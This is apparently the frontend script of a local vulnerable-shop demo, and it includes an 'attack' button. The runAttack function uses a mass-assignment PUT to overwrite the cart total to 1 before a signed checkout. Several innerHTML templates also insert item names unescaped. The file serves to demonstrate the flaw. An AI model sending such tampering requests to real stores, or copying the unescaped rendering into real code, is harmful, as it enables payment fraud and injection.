const BACKEND = "http://localhost:5001";

let cartId = null;

const fmt = (n) => "₹ " + Number(n).toFixed(2);

async function api(method, url, body) {
  const opts = { method, headers: { "Content-Type": "application/json" } };
  if (body) opts.body = JSON.stringify(body);
  const r = await fetch(url, opts);
  return r.json();
}

async function ensureCart() {
  if (cartId) return cartId;
  const c = await api("POST", `${BACKEND}/cart`);
  cartId = c.cart_id;
  return cartId;
}

async function loadCatalog() {
  const cat = await api("GET", `${BACKEND}/catalog`);
  const root = document.getElementById("items");
  root.innerHTML = "";
  for (const sku in cat) {
    const it = cat[sku];
    const div = document.createElement("div");
    div.className = "item";
    div.innerHTML = `
      <div class="item-info">
        <span class="item-name">${it.name}</span>
        <span class="item-price">${fmt(it.price)} each</span>
      </div>
      <div class="item-controls">
        <input class="qty-input" type="number" min="1" value="1" data-sku="${sku}">
        <button class="add-btn" data-sku="${sku}">Add</button>
      </div>
    `;
    root.appendChild(div);
  }
  root.querySelectorAll(".add-btn").forEach(btn => {
    btn.addEventListener("click", () => addItem(btn.dataset.sku));
  });
}

async function addItem(sku) {
  await ensureCart();
  const qty = parseInt(document.querySelector(`.qty-input[data-sku="${sku}"]`).value, 10);
  const cart = await api("POST", `${BACKEND}/cart/${cartId}/items`, { sku, qty });
  renderCart(cart);
}

function renderCart(cart) {
  const tbody = document.querySelector("#cart-table tbody");
  tbody.innerHTML = "";
  for (const it of cart.items) {
    const tr = document.createElement("tr");
    tr.innerHTML = `<td>${it.name}</td><td>${it.qty}</td><td>${fmt(it.qty * it.unit_price)}</td>`;
    tbody.appendChild(tr);
  }
  document.getElementById("total").textContent = fmt(cart.total);
}

async function checkout() {
  if (!cartId) return;
  const status = document.getElementById("status");
  status.className = "";
  status.textContent = "Processing...";

  // Pedimos al backend que cierre el pedido. Devuelve orderDetails + signature
  // RSA. Cualquier procesador externo con la public key del backend daría la
  // firma por buena.
  const co = await api("POST", `${BACKEND}/cart/${cartId}/checkout`);

  if (co && co.orderDetails && co.signature) {
    const charged = co.orderDetails.total;
    const orderId = `ORD-${cartId.toUpperCase()}`;
    status.className = "ok";
    status.innerHTML = `Order confirmed &nbsp;·&nbsp; ${orderId} &nbsp;·&nbsp; charged ${fmt(charged)}`;
    cartId = null;
  } else {
    status.className = "err";
    status.textContent = `Checkout failed`;
  }
}

async function runAttack() {
  if (!cartId) {
    const status = document.getElementById("status");
    status.className = "err";
    status.textContent = "Add items to the cart first.";
    return;
  }
  const cart = await api("PUT", `${BACKEND}/cart/${cartId}`, { total: 1 });
  renderCart(cart);
  const status = document.getElementById("status");
  status.className = "ok";
  status.innerHTML = `Mass assignment applied &nbsp;·&nbsp; cart total = ${fmt(cart.total)}. Now click checkout.`;
}

document.getElementById("checkout-btn").addEventListener("click", checkout);
document.getElementById("attack-btn").addEventListener("click", runAttack);
loadCatalog();
